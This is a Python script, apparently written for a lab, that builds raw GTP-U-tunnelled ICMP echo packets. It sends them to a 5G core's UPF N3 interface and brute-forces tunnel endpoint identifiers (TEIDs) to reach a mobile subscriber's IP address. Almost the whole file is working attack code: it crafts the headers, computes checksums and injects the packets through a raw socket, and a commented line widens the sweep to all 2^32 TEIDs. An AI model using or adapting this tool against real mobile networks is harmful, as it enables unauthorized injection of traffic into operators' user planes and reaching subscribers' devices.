import socket
import struct
import select
import binascii
import threading

# Define the IP and UDP headers
IP_HEADER = struct.Struct("!BBHHHBBH4s4s")
UDP_HEADER = struct.Struct("!HHHH")

# Define the GTP-U header
GTPU_HEADER = struct.Struct("!BBHL")

# Define the ICMP header
ICMP_HEADER = struct.Struct("!BBHHH")

# Define the IP and UDP checksum functions
def ip_checksum(data):
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + data[i+1]
        s = s + w
    s = (s >> 16) + (s & 0xffff)
    s = ~s & 0xffff
    return s

def udp_checksum(data, src_ip, dst_ip):
    src_addr = socket.inet_aton(src_ip)
    dst_addr = socket.inet_aton(dst_ip)
    proto = socket.IPPROTO_UDP
    udp_len = len(data)
    pad = b'\x00' if udp_len % 2 == 1 else b''
    pseudo_header = src_addr + dst_addr + struct.pack('!BBH', 0, proto, udp_len)
    checksum_data = pseudo_header + data + pad
    return ip_checksum(checksum_data)

def receive_icmp_response(sock):
    # Bind the ICMP socket to the inner source IP address
    # sock.bind((outer_src_ip, 0))

    while True:
        data, addr = sock.recvfrom(1024)
        icmp_header = data[20:28]
        icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq = ICMP_HEADER.unpack(icmp_header)
        payload = int.from_bytes(data[28:], byteorder='big')

        print(f"Received ICMP Response - Payload: {payload}")
        break

def send_icmp_request(raw_sock):
 # Define the inner and outer IP addresses
 inner_dst_ip = "10.45.0.2" # UE IP
 inner_src_ip = "192.168.56.130" # your internet IP
 outer_dst_ip = "192.168.56.120" # UPF N3 IP
 outer_src_ip = "192.168.56.130" # your internet IP

 # Define the UDP ports
 udp_src_port = 2152 # GTP-U port
 udp_dst_port = 2152 # GTP-U port

 # Define the GTP-U parameters
 gtpu_version = 1 # GTP version 1
 gtpu_flags = 0x30 # Protocol type and extension header flag bits set to 1
 gtpu_type = 255 # G-PDU
 gtpu_length = 0 # To be calculated later
 gtpu_teid = 0 # To be brute forced later

 # Define the ICMP parameters
 icmp_type = 8 # Echo request
 icmp_code = 0 # No code
 icmp_checksum = 0 # To be calculated later
 icmp_id = 1234 # Arbitrary identifier
 icmp_seq = 1 # Sequence number

 # Loop through all possible TEID values from 0 to 2^32 - 1. Salim. Change the range as you please.
 #for teid in range(0, (1 << 32)):
 for teid in range(1, 100):
    # Build the ICMP header with the current sequence number and checksum
    icmp_header_data = ICMP_HEADER.pack(icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq)
    payload_data = struct.pack("!L", teid)
    packet_data = icmp_header_data + payload_data # Concatenate the header and the payload
    icmp_checksum_data = ip_checksum(packet_data)
    icmp_header_data = ICMP_HEADER.pack(icmp_type, icmp_code, icmp_checksum_data, icmp_id, icmp_seq)
    packet_data = icmp_header_data + payload_data # Concatenate the header and the payload

    # Build the inner IP header with the current checksum
    inner_ip_ver_ihl = (4 << 4) + (IP_HEADER.size >> 2) # Version and header length
    inner_ip_tos = 0 # Type of service
    inner_ip_tot_len = IP_HEADER.size + ICMP_HEADER.size + 4 # Total length
    inner_ip_id = teid & 0xffff # Identification (use lower bits of TEID)
    inner_ip_frag_off = 0 # Fragment offset
    inner_ip_ttl = 64 # Time to live
    inner_ip_proto = socket.IPPROTO_ICMP # Protocol
    inner_ip_check = 0 # Checksum (to be calculated later)
    inner_ip_saddr = socket.inet_aton(inner_src_ip) # Source address
    inner_ip_daddr = socket.inet_aton(inner_dst_ip) # Destination address

    inner_ip_header_data = IP_HEADER.pack(inner_ip_ver_ihl, inner_ip_tos, inner_ip_tot_len,
                                          inner_ip_id, inner_ip_frag_off, inner_ip_ttl,
                                          inner_ip_proto, inner_ip_check,
                                          inner_ip_saddr, inner_ip_daddr)

    inner_ip_checksum_data = ip_checksum(inner_ip_header_data)
    inner_ip_header_data = IP_HEADER.pack(inner_ip_ver_ihl, inner_ip_tos, inner_ip_tot_len,
                                          inner_ip_id, inner_ip_frag_off, inner_ip_ttl,
                                          inner_ip_proto, inner_ip_checksum_data,
                                          inner_ip_saddr, inner_ip_daddr)

    # Build the GTP-U header with the current TEID and length
    gtpu_length_data = GTPU_HEADER.size + inner_ip_tot_len # Length of GTP-U header and inner IP packet
    gtpu_version_flags = (gtpu_version << 5) | gtpu_flags
    gtpu_header_data = GTPU_HEADER.pack(gtpu_version_flags, gtpu_type, gtpu_length_data, teid)

    # Build the outer IP header with the current checksum
    outer_ip_ver_ihl = (4 << 4) + (IP_HEADER.size >> 2) # Version and header length
    outer_ip_tos = 0 # Type of service
    outer_ip_tot_len = IP_HEADER.size + UDP_HEADER.size + gtpu_length_data # Total length
    outer_ip_id = 0 # Identification
    outer_ip_frag_off = 0 # Fragment offset
    outer_ip_ttl = 64 # Time to live
    outer_ip_proto = socket.IPPROTO_UDP # Protocol
    outer_ip_check = 0 # Checksum (to be calculated later)
    outer_ip_saddr = socket.inet_aton(outer_src_ip) # Source address
    outer_ip_daddr = socket.inet_aton(outer_dst_ip) # Destination address

    outer_ip_header_data = IP_HEADER.pack(outer_ip_ver_ihl, outer_ip_tos, outer_ip_tot_len,
                                          outer_ip_id, outer_ip_frag_off, outer_ip_ttl,
                                          outer_ip_proto, outer_ip_check,
                                          outer_ip_saddr, outer_ip_daddr)

    outer_ip_checksum_data = ip_checksum(outer_ip_header_data)
    outer_ip_header_data = IP_HEADER.pack(outer_ip_ver_ihl, outer_ip_tos, outer_ip_tot_len,
                                          outer_ip_id, outer_ip_frag_off, outer_ip_ttl,
                                          outer_ip_proto, outer_ip_checksum_data,
                                          outer_ip_saddr, outer_ip_daddr)

    # Build the UDP header with the current checksum
    udp_len = UDP_HEADER.size + gtpu_length_data # Length of UDP header and GTP-U header and inner IP packet
    udp_check = 0 # Checksum (to be calculated later)

    udp_header_data = UDP_HEADER.pack(udp_src_port, udp_dst_port, udp_len, udp_check)
    udp_checksum_data = udp_checksum(udp_header_data + gtpu_header_data + inner_ip_header_data + packet_data,
                                          outer_src_ip, outer_dst_ip)
    udp_header_data = UDP_HEADER.pack(udp_src_port, udp_dst_port, udp_len, udp_checksum_data)

    # Build the final packet by concatenating all the headers and data
    packet = outer_ip_header_data + udp_header_data + gtpu_header_data + inner_ip_header_data + packet_data

    # Send the packet to the destination address using the raw socket
    raw_sock.sendto(packet, (outer_dst_ip, 0))

 
    # Increment the sequence number for the next ICMP request
    icmp_seq += 1

def main():
    icmp_send_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    icmp_recv_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    
    recv_thread = threading.Thread(target=receive_icmp_response, args=(icmp_recv_sock,))
    recv_thread.start()

    send_icmp_request(icmp_send_sock)

    recv_thread.join()
    icmp_send_sock.close()
    icmp_recv_sock.close()

if __name__ == "__main__":
    main()
